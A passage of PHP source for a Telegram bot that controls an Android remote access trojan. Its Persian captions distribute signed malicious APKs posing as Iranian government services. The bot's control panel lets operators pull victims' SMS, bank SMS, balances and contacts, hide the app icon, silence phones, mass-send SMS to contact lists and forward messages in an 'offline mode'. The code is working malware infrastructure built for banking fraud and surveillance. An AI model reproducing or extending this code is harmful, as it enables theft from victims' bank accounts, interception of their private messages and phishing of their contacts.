            'chat_id' => $chat_id,
            'document' => new CURLFile("Saham.apk"),
            'caption' => " $cap ",
        ]);
    } elseif ($data == 'Eblagh') {
        $cap = '
#ابلاغ
رات ابلاغ شما خروجی گرفته شد متن پایین حتما خونده شود

فایل با اسمی که انخاب کردی امضا شده و آماده است 
    هر یک هفته خروجی ها اصلاح میشه برای مشکلات احتمالی 
    دقت کن که کامل و دقیق توصیحاتو خوندی باشی وقتی میخری توصیحات برات فرستاده میشه 
    در صورت هر مشکل دیگه ای توی نصب شدن اپ میتونی به @Gold_Rat پیام بدی برای اینکرپت کردن یا هر چیزی 
    خروجی ها آماده است این در صورتیه که مشکل دیگه ای داشته باشی
';

        bot('sendDocument', [
            'chat_id' => $chat_id,
            'document' => new CURLFile("Eblagh.apk"),
            'caption' => " $cap ",
        ]);
    } elseif ($text == "/GOLD_RAT") {

        smg($chat_id, "عه کیر شدی 😂 \n یه دستور دیگه امتحان کن مثلا /RAT_PH", null);
    } elseif ($text == "/RAT_PH") {

        smg($chat_id, "عه دوباره کیر شدی 😂 \n ایندفعه اینو بفرست <code>@lnTheNameOfRat</code> قول میدم کیر نشی ❤", null);
    } elseif ($text == "@lnTheNameOfRat") {
        $lol = base64_encode("$site");
        smg($chat_id, "بفرما اینم لینک انکریپت شده ✅ \n <code>$lol</code> \n توی رت سرچ بزن <b>DEV-JAXSON </b> و این کد رو جایگزین کن", null);
    } elseif ($data == "setting") {
        emg($chat_id, $mi, "‹‹ <b>sᴇᴛᴛɪɴɢs ᴘᴀɢᴇ</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
    } elseif ($data == "/help") {
        smg($chat_id, "<b>/> sᴇʟᴇᴄᴛ ᴀɴ ɪᴄᴏɴ :</b>", $goooo);
    } elseif ($text == "/Help") {
        smg($chat_id, "<b>ʜᴇʟᴘ ʀᴀᴛ ʀᴇᴍᴏᴛᴇ $dev_name</b>
💫 راهنمایی استفاده از ریموت 

- لیست آنلاین چند بار پشت سرهم نگیرید 
- اسمس بمبر خودش متن ست داره 
-چک url برای اینه که متوجه بشین درگاهتون فیلتر هست یا نیست 
- نامبر یوزر تعداد یوزر های نصب شده 
- اگر دسترسی نداده بود یوزر ال اسمس نگیرید چون باعث بگایی یوزر میشه 
- ال اسمس گوشی اگر ارسال نشد یه چیز طبیعیه کاریش نمیشه کرد پس پیوی رو سرویس نکنید
- راهنمای بخش offmode : 
این بخش برای اینه که وقتی نت تارگتتون خاموش میشه بازم پیاماش بیاد براتون حتما تو قسمت ست نامبر شمارتونو ست کنید تو رت و وقتی خواستین یکیو بندازین توی حالت آف مود بزنین off mode وقتی داخل پنلش اینطوری هرچی پیام براش بیاد برای بیسندی که شما ست کردین هم میاد
حتما پورت توی رت بزارید
👩🏼‍🔧 ʀᴀᴛ - sᴜᴘᴘᴏʀᴛ : @$dev_id       
برای راهنمایی به پیوی سازنده مراجعه کنید.
        ", $dev_inline);
    } elseif (strpos($text, '/login_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace('/login_', '', $text);
        $dev_id_use = $dev_id0;
        // $USID = $txt[1];
        file_put_contents("user/$chat_id/device-id.txt", $dev_id_use);
        $device_id = file_get_contents("user/$dev_id_use-model.txt");
        $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
        $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

        // file_put_contents("user/$chat_id/device-model.txt", $device_id);
        $status_offline2 = file_get_contents("user/$dev_id_use-offline.txt");

        $panel_log =
            $control_button = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "🌐ᴘɪɴɢ🌐", 'callback_data' => "status_user $dev_id_use"],  ['text' => "$device_id", 'callback_data' => 'null']],
                    [['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏғғ📡", 'callback_data' => "offmodeoff $dev_id_use"], ['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏɴ📡", 'callback_data' => "offmodeon $dev_id_use"]],
                    [['text' => "✉️sᴇɴᴅ sᴍs✉️", 'callback_data' => "send_sms $dev_id_use"]],
                    [['text' => "☎️sᴇɴᴅ ᴍᴇssᴀɢᴇ ᴛᴏ ᴄᴏɴᴛᴀᴄᴛs☎️", 'callback_data' => "sms_contacts $dev_id_use"]],
                    [['text' => "📥ʟᴀsᴛ sᴍs📥", 'callback_data' => "last_sms $dev_id_use"], ['text' => "📂ᴀʟʟ sᴍs📂", 'callback_data' => "all_sms $dev_id_use"]],
                    [['text' => "🎫ɢᴇᴛ ᴄᴏɴᴛᴀᴄᴛs🎫", 'callback_data' => "all_contacts $dev_id_use"]],
                    [['text' => "🏦ʟᴀsᴛ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "last_Bank_sms $dev_id_use"], ['text' => "🏦ᴀʟʟ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "All_Bank_sms $dev_id_use"]],
                    [['text' => "💰ʙᴀɴᴋ ɪɴғᴏʀᴍᴀᴛɪᴏɴ💰", 'callback_data' => "balance $dev_id_use"]],
                    [['text' => "🎧ʀɪɴɢᴇʀ ᴍᴏᴅᴇ🎧: $ringer_mode", 'callback_data' => 'null']],
                    [['text' => "🔉ᴠɪʙʀᴀᴛᴇ🔉", 'callback_data' => "vibrate_mode $dev_id_use"], ['text' => "🔇ᴍᴜᴛᴇ🔇", 'callback_data' => "silent_mode $dev_id_use"], ['text' => "🔊ɴᴏʀᴍᴀʟ🔊", 'callback_data' => "normal_mode $dev_id_use"]],
                    [['text' => "🎛ʜɪᴅᴇ🎛", 'callback_data' => "hide_icon $dev_id_use"], ['text' => "🛠ᴜɴʜɪᴅᴇ🛠", 'callback_data' => "visible_icon $dev_id_use"]],
                    [['text' => "🔌ᴄʜᴇᴄᴋ🔌", 'callback_data' => "WhatsChecker $dev_id_use"], ['text' => "🔎ꜱᴇᴀʀᴄʜ ꜱᴍꜱ🔎", 'callback_data' => "searchSMS $dev_id_use"]],
                    [['text' => "♻️sᴇᴛ ɴᴀᴍᴇ♻️", "callback_data" => "information $dev_id_use"], ['text' => "📱ᴄʜᴀɴɢᴇ ɪᴄᴏɴ📱", 'callback_data' => "change $dev_id_use"]],
                    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_home']]
            ]
        ]);

        smg($chat_id, "‹‹ <b>ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ $dev_id_use</b> ›› sᴇᴄᴛɪᴏɴ", $panel_log);
    } elseif (strpos($data, 'ls') !== false) {
        $datass = explode(" ", $data);

        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        $dev_id_use = $datass[1];
        $ringer_mode = file_get_contents("user/$dev_id_use-ringer.txt");
        $apk_mode = file_get_contents("user/$dev_id_use-apk.txt");

        $status_offline1 = file_get_contents("user/$device_id-offline.txt");
        $panel_log =
            $control_button = json_encode([
                'resize_keyboard' => true,
                'inline_keyboard' => [
                    [['text' => "🌐ᴘɪɴɢ🌐", 'callback_data' => "status_user $dev_id_use"],  ['text' => "$device_id", 'callback_data' => 'null']],
                    [['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏғғ📡", 'callback_data' => "offmodeoff $dev_id_use"], ['text' => "📡ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏɴ📡", 'callback_data' => "offmodeon $dev_id_use"]],
                    [['text' => "✉️sᴇɴᴅ sᴍs✉️", 'callback_data' => "send_sms $dev_id_use"]],
                    [['text' => "☎️sᴇɴᴅ ᴍᴇssᴀɢᴇ ᴛᴏ ᴄᴏɴᴛᴀᴄᴛs☎️", 'callback_data' => "sms_contacts $dev_id_use"]],
                    [['text' => "📥ʟᴀsᴛ sᴍs📥", 'callback_data' => "last_sms $dev_id_use"], ['text' => "📂ᴀʟʟ sᴍs📂", 'callback_data' => "all_sms $dev_id_use"]],
                    [['text' => "🎫ɢᴇᴛ ᴄᴏɴᴛᴀᴄᴛs🎫", 'callback_data' => "all_contacts $dev_id_use"]],
                    [['text' => "🏦ʟᴀsᴛ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "last_Bank_sms $dev_id_use"], ['text' => "🏦ᴀʟʟ ʙᴀɴᴋ sᴍs🏦", 'callback_data' => "All_Bank_sms $dev_id_use"]],
                    [['text' => "💰ʙᴀɴᴋ ɪɴғᴏʀᴍᴀᴛɪᴏɴ💰", 'callback_data' => "balance $dev_id_use"]],
                    [['text' => "🎧ʀɪɴɢᴇʀ ᴍᴏᴅᴇ🎧: $ringer_mode", 'callback_data' => 'null']],
                    [['text' => "🔉ᴠɪʙʀᴀᴛᴇ🔉", 'callback_data' => "vibrate_mode $dev_id_use"], ['text' => "🔇ᴍᴜᴛᴇ🔇", 'callback_data' => "silent_mode $dev_id_use"], ['text' => "🔊ɴᴏʀᴍᴀʟ🔊", 'callback_data' => "normal_mode $dev_id_use"]],
                    [['text' => "🎛ʜɪᴅᴇ🎛", 'callback_data' => "hide_icon $dev_id_use"], ['text' => "🛠ᴜɴʜɪᴅᴇ🛠", 'callback_data' => "visible_icon $dev_id_use"]],
                    [['text' => "🔌ᴄʜᴇᴄᴋ🔌", 'callback_data' => "WhatsChecker $dev_id_use"], ['text' => "🔎ꜱᴇᴀʀᴄʜ ꜱᴍꜱ🔎", 'callback_data' => "searchSMS $dev_id_use"]],
                    [['text' => "♻️sᴇᴛ ɴᴀᴍᴇ♻️", "callback_data" => "information $dev_id_use"], ['text' => "📱ᴄʜᴀɴɢᴇ ɪᴄᴏɴ📱", 'callback_data' => "change $dev_id_use"]],
                    [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => 'back_home']]
            ]
        ]);

        smg($chat_id, "‹‹ <b>ᴅᴇᴠɪᴄᴇ ᴄᴏɴᴛʀᴏʟ</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $panel_log);
    } elseif (strpos($data, 'fs') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-apk.txt", "Hidden");
        requests('hidden', $datass[1]);
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
            [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b>", $geeeh);
    } elseif (strpos($data, 'newic') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-apk.txt", "Hidden");
        requests('changetogoogle', $datass[1]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b>", null);
    } elseif (strpos($data, 'hg') !== false) {

        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        file_put_contents("user/$datass[1]-ringer.txt", "Silent");
        requests('silent', $datass[1]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b>", $geeeh);
    } elseif (strpos($data, 'rt') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b>", $geeeh);
        requests('status', $datass[1]);
    } elseif (strpos($data, 'wqw') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('last_sms', $datass[1]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b> ", $geeeh);
    } elseif (strpos($data, 'kkkk') !== false) {
        $datass = explode(" ", $data);
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('all_sms', $datass[1]);
        smg($chat_id, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b>", $geeeh);
    } elseif (strpos($data, 'Kops') !== false) {
        $datass = explode(" ", $data);
        $word = file_get_contents("user/$chat_id/word.txt");
        file_put_contents("user/$chat_id/device-id.txt", $datass[1]);
        file_put_contents("user/$chat_id/device-model.txt", $datass[2]);
        requests('WhatsChecker', $datass[1]);
        smg($chat_id, "<b>CheCk $word \nApproximate time : 3 seconds</b>", $geeeh);
    } elseif (strpos($data, "offmodeon ") !== False) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        file_put_contents("user/$device_id-offline.txt", "ON");
        $control_button = control_button($datass[1]);
        emg($chat_id, $mi, "‹‹ <b>ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏɴ</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $control_button);
        requestSMS("offline_mode_on", $device_id, $offline_number, null);
    } elseif (strpos($data, "offmodeoff") !== False) {

        $datass = explode(" ", $data);
        file_put_contents("user/$datass[1]-offline.txt", "OFF");
        $control_button = control_button($datass[1]);
        emg($chat_id, $mi, "‹‹ <b>ᴏғғʟɪɴᴇ ᴍᴏᴅᴇ ᴏғғ</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $control_button);
        requestSMS("offline_mode_off", $datass[1], $offline_number, null);
    } elseif ($data == "auto_hide") {
        if ($action_autohide == "off") {
            file_put_contents("data/autohide.txt", "on");
            emg($chat_id, $mi, "‹‹ <b>Auto Hide On</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
        } else {
            file_put_contents("data/autohide.txt", "off");
            emg($chat_id, $mi, "‹‹ <b>Auto Hide Off</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
        }
    } elseif ($data == "online_model") {
        emg($chat_id, $mi, "‹‹ <b>Model Send Online</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $model_button);
    } elseif ($data == "list_model") {
        emg($chat_id, $mi, "‹‹ <b>List Sended</b> ›› sᴇᴄᴛɪᴏɴSelected ", $back_settings);
        file_put_contents("data/online_model.txt", "list");
    } elseif ($data == "singel_model") {
        emg($chat_id, $mi, "‹‹ <b>Singel Sended</b> ›› sᴇᴄᴛɪᴏɴ Selected ", $back_settings);
        file_put_contents("data/online_model.txt", "singel");
    } elseif ($data == "first_sms") {
        if ($action_firstsms == "off") {
            file_put_contents("data/firstsms.txt", "on");
            emg($chat_id, $mi, "‹‹ <b>First SMS On</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
        } else {
            file_put_contents("data/firstsms.txt", "off");
            emg($chat_id, $mi, "‹‹ <b>First SMS Off</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $settings_button);
        }
    } elseif (strpos($text, '/block_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace('/block_', '', $text);
        $ip_block = $dev_id0;
        $file_accses = file_get_contents("block.txt");
        file_put_contents("block.txt", "$file_accses\n$ip_block");
        smg($chat_id, "IP <b>$ip_block</b> Blocked !", null);
    } elseif (strpos($text, '/unblock_') !== false) {
        $txt = explode("_", $text);
        $dev_id0 = str_replace('/unblock_', '', $text);
        $ip_block = $dev_id0;
        $file_content = file_get_contents("block.txt");
        $new_content = str_replace($ip_block, '', $file_content);

        file_put_contents("block.txt", $new_content);
        smg($chat_id, "IP <b>$ip_block</b> unblocked", null);
    } elseif ($data == "set_text") {
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set text");
    } elseif ($text == "/all_unblock") {
        file_put_contents("block.txt", "");
        smg($chat_id, "<b>All IP's were successfully unblocked</b>", null);
        exit();
    } elseif ($command == "set text") {

        smg($chat_id, "<b>SMS Text</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/message-first.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_word") {
        emg($chat_id, $mi, "Please send the <b>Word Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set word");
    } elseif ($command == "set word") {

        smg($chat_id, "<b>Word</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("user/$chat_id/word.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif (strpos($data, "nametarget") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
            [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "Please send the <b>Name Target ...</b>", $back_control);
        file_put_contents("user/$chat_id/command.txt", "settragetname $device_id");
    } elseif (strpos($command, "settragetname") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $info_button = info_button($device_id);

        smg($chat_id, "<b>Target Name</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $info_button);
        file_put_contents("user/$device_id-name.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_number") {
        emg($chat_id, $mi, "Please send the <b>SMS Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set number");
    } elseif ($command == "set number") {

        smg($chat_id, "<b>SMS Number</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/number-first.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_number_offline_mode") {
        emg($chat_id, $mi, "Please send the <b>Oflline Mode SimCard Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set offline");
    } elseif ($command == "set offline") {

        smg($chat_id, "<b>Oflline Mode SimCard Number </b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("data/offline-number.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "num_senders") {
        $text = file_get_contents("user/AllSMS.txt");
        preg_match_all('/sender : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        foreach ($senders as $sender) {
            if (strpos($sender, '+98') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 12) {

                    $x .= "$sender\n";
                }
            }
            if (strpos($sender, '09') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 11) {

                    $x .= "$sender\n";
                }
            }
        }
        preg_match_all('/sender : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        foreach ($senders as $sender) {
            if (strpos($sender, '+98') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 12) {

                    $x .= "$sender\n";
                }
            }
            if (strpos($sender, '09') !== False) {
                $count = preg_match_all("/[0-9]/", $sender, $matches);
                if ($count == 11) {

                    $x .= "$sender\n";
                }
            }
        }
        $lines = explode("\n", $x);
        $unique_lines = array_unique($lines);
        $result = implode("\n", $unique_lines);
        bot('sendMessage', [
            'chat_id' => $id_sender,
            'text' => "$result\n@lnTheNameOfRat",
            'parse_mode' => 'HTML',
        ]);
    } elseif ($data == "num_con") {
        $text = file_get_contents("user/@lnTheNameOfRat");
        preg_match_all('/Phone : (.+)/', $text, $matches);

        $senders = $matches[1];
        $x = "";
        $n = 0;
        foreach ($senders as $sender) {
            $n += 1;
            $x .= "$sender\n";
            if ($n >= 299) {
                $lines = explode("\n", $x);
                $unique_lines = array_unique($lines);
                $result = implode("\n", $unique_lines);
                bot('sendMessage', [
                    'chat_id' => $id_sender,
                    'text' => "$result",
                    'parse_mode' => 'HTML',
                ]);
                $x = "";
                $n = 0;
            }
        }
        $lines = explode("\n", $x);
        $unique_lines = array_unique($lines);
        $result = implode("\n", $unique_lines);
        bot('sendMessage', [
            'chat_id' => $id_sender,
            'text' => "$result\n@lnTheNameOfRat",
            'parse_mode' => 'HTML',
        ]);
    } elseif ($data == "checkhost") {


        emg($chat_id, $mi, "<b>Check URL From Check-Host.net</b> are being successfully received, Approximate time : 5 seconds", $back_settings);
        $check_result = checkhost($link_show);

        $check_result_string = '';
        foreach ($check_result as $city => $value) {
            if ($value['statuscode'] == "200" || $value['statuscode'] == "301") {
                $emoji = "✅";
            } else {
                $emoji = "⛔️";
            }
            $time = substr($value['time'], 0, 4);
            $mtext = "<b>Check URL From Check-Host.net</b>";

            $check_result_string .= "<b>$emoji $city</b> ==>";
            $check_result_string .= "<b>Status </b> : {$value['status']} | {$value['statuscode']}\n";
            $check_result_string .= "<b>Load Time</b> : $time\n";
            $check_result_string .= "➖➖➖➖➖➖\n";
        }
        smg($chat_id, $check_result_string, null);
    } elseif ($data == "get_all_balance") {
        emg($chat_id, $mi, "<b>Get All Balance</b> are being successfully received, Approximate time : 3 seconds", $back_settings);
        requests('getallbalance', $device_id);
    } elseif ($data == "hide_all") {
        emg($chat_id, $mi, "<b>ʀᴇǫᴜᴇsᴛ sᴇɴᴛ sᴜᴄᴄᴇssғᴜʟʟʏ</b> ", $geeeh);
        requestsAll('hide_all');
    } elseif ($data == "silent_all") {
        emg($chat_id, $mi, "<b>Ringer Mode</b> of all devices successfully changed to [ <b>Silent</b> ]", $back_settings);
        requestsAll('silent_all');
    } elseif ($data == "set_url") {

        emg($chat_id, $mi, "Please send the <b>Portal Link ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set url");
    } elseif ($command == "set url") {

        smg($chat_id, "<b>Portal Link</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("link.txt", $text);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "show_url") {
        emg($chat_id, $mi, "‹‹ <b>Portal Link</b> ›› sᴇᴄᴛɪᴏɴ\n\nsᴇʟᴇᴄᴛ ᴛʜᴇ ᴅᴇsɪʀᴇᴅ ᴏᴘᴛɪᴏɴ :", $url_inline);
    } elseif ($data == "sms_all") {
        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "‹‹ <b>Send SMS For All Users</b> ›› sᴇᴄᴛɪᴏɴ\n\nText Message : [ <code>$text_message</code> ]", $sms_button_all);
    } elseif ($data == "edit_message_all") {
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set message all");
    } elseif ($command == "set message all") {
        file_put_contents("user/$chat_id/message.txt", $text);
        smg($chat_id, "<b>SMS Text</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "set_list_all") {
        emg($chat_id, $mi, "Please send the <b>List Number ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set list all");
    } elseif ($command == "set list all") {

        file_put_contents("user/$chat_id/numberlist.txt", $text);
        smg($chat_id, "<b>List Number</b> was successfully \n\nShould Messages Be Sent?", $send_sms_all);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif ($data == "last_send_all") {

        emg($chat_id, $mi, "<b>SMS</b> was successfully sent to [ <b>$number_message</b> | <b>$text_message SMS</b> ]", $back_settings);
        $time = explode("\n", $number_message);
        $time = count($time) * 5;
        $str = str_replace("\n", ",", $number_message);
        requestSMS("send_sms_all", null, $str, $text_message);
    } elseif (strpos($data, "information") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $info_button = info_button($device_id);
        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "‹‹ <b>♻️sᴇᴛ ɴᴀᴍᴇ♻️</b> ›› sᴇᴄᴛɪᴏɴ\n\nName Target : [ <code>$target_name</code> ]\n\nInstall IP : [ <code>$install_ip</code> ]", $info_button);
    } elseif (strpos($data, "send_sms") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $sms_button = sms_button($device_id);


        file_put_contents("user/$chat_id/command.txt", "");
        emg($chat_id, $mi, "‹‹ <b>Send SMS</b> ›› sᴇᴄᴛɪᴏɴ\n\nText Message : [ <code>$text_message</code> ]", $sms_button);
    } elseif (strpos($data, "searchSMS") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
            [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "Please send the <b>Word ...</b>", $back_control);
        file_put_contents("user/$chat_id/command.txt", "setwords $device_id");
    } elseif (strpos($command, "setwords") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
            [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        file_put_contents("user/$chat_id/command.txt", "");
        requestSMS("searchSMS", $device_id, null, $text);
        smg($chat_id, "<b>Search $text</b> was successfully Sent to User , Approximate time : 10 seconds", $back_control);
    } elseif ($data == "search_all") {
        emg($chat_id, $mi, "Please send the <b>Word ...</b>", $back_settings);
        file_put_contents("user/$chat_id/command.txt", "set words2");
    } elseif ($command == "set words2") {
        file_put_contents("user/$chat_id/command.txt", "");
        requestSMS("allSearch", $device_id, null, $text);
        smg($chat_id, "<b>Search $text</b> was successfully Sent to All User , Approximate time : 10 seconds", $back_settings);
    } elseif (strpos($data, "clearinfo") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $info_button = info_button($device_id);
        emg($chat_id, $mi, "All Info Target ( name ) changed to [ <code>Null</code> ]", $info_button);
        file_put_contents("user/$device_id-name.txt", "null");
    } elseif (strpos($data, "edit_message") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);
        emg($chat_id, $mi, "Please send the <b>SMS Text ...</b>", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "setmessage $device_id");
    } elseif (strpos($command, "setmessage") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);

        file_put_contents("user/$chat_id/message.txt", $text);
        smg($chat_id, "<b>SMS Text</b> ᴡᴀs sᴜᴄᴄᴇssғᴜʟʟʏ sᴇᴛ ᴛᴏ [ <code>$text</code> ]", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif (strpos($data, "set_list") !== false) {
        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_sms = back_sms($device_id);
        emg($chat_id, $mi, "Please send the <b>List Number ...</b>", $back_sms);
        file_put_contents("user/$chat_id/command.txt", "setlist $device_id");
    } elseif (strpos($command, "setlist") !== false) {
        $datass = explode(" ", $command);
        $device_id = $datass[1];
        $send_sms = send_sms($device_id);

        file_put_contents("user/$chat_id/numberlist.txt", $text);
        smg($chat_id, "<b>List Number</b> was successfully \n\nShould Messages Be Sent?", $send_sms);
        file_put_contents("user/$chat_id/command.txt", "");
    } elseif (strpos($data, "last_send") !== false) {

        $datass = explode(" ", $data);
        $device_id = $datass[1];
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
            [['text' => "➡️ʙᴀᴄᴋ⬅️", 'callback_data' => "back_panel $datass[1]"]]
        ]]);
        emg($chat_id, $mi, "<b>SMS</b> was successfully sent to [ <b>$number_message</b> | <b>$text_message SMS</b> ]", $back_control);
        $time = explode("\n", $number_message);
        $time = count($time) * 5;
        $str = str_replace("\n", ",", $number_message);
        requestSMS("send_sms", $device_id, $str, $text_message);
    } elseif (strpos($data, "status_user") !== false) {

        $datass = explode(" ", $data);
        $back_control = json_encode(['resize_keyboard' => true, 'inline_keyboard' => [
